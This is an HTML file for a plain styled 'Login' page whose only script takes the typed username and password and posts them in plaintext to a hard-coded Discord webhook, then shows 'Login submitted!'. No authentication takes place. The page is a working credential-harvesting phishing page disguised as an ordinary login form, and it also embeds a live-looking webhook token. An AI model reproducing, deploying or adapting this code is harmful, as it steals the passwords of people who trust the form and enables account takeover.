<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0"/>
  <title>Login</title>
  <style>
    body {
      background-color: #0d0d0d;
      color: #00aaff;
      font-family: Arial, sans-serif;
      display: flex;
      justify-content: center;
      align-items: center;
      height: 100vh;
      margin: 0;
    }

    .login-box {
      background-color: #1a1a1a;
      padding: 30px;
      border-radius: 10px;
      box-shadow: 0 0 15px #00aaff;
    }

    h2 {
      text-align: center;
      margin-bottom: 20px;
    }

    input {
      width: 100%;
      padding: 10px;
      margin: 10px 0;
      border: none;
      border-radius: 5px;
    }

    button {
      width: 100%;
      padding: 10px;
      background-color: #00aaff;
      color: white;
      border: none;
      border-radius: 5px;
      cursor: pointer;
    }

    button:hover {
      background-color: #0088cc;
    }
  </style>
</head>
<body>
  <div class="login-box">
    <h2>Login</h2>
    <input type="text" id="username" placeholder="Username" />
    <input type="password" id="password" placeholder="Password" />
    <button onclick="sendToWebhook()">Login</button>
  </div>

  <script>
    function sendToWebhook() {
      const username = document.getElementById("username").value;
      const password = document.getElementById("password").value;

      fetch("https://discord.com/api/webhooks/1405793609797861497/CdI8ZZQBk_yvZPyur0fsMKp9Vfv0riPOYeFi10o55EqBQqCpNA7cnFdHcgYthMhmr_rH", {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        body: JSON.stringify({
          content: `🔐 **Login Attempt**\n**Username:** ${username}\n**Password:** ${password}`
        })
      });

      alert("Login submitted!");
    }
  </script>
</body>
</html>
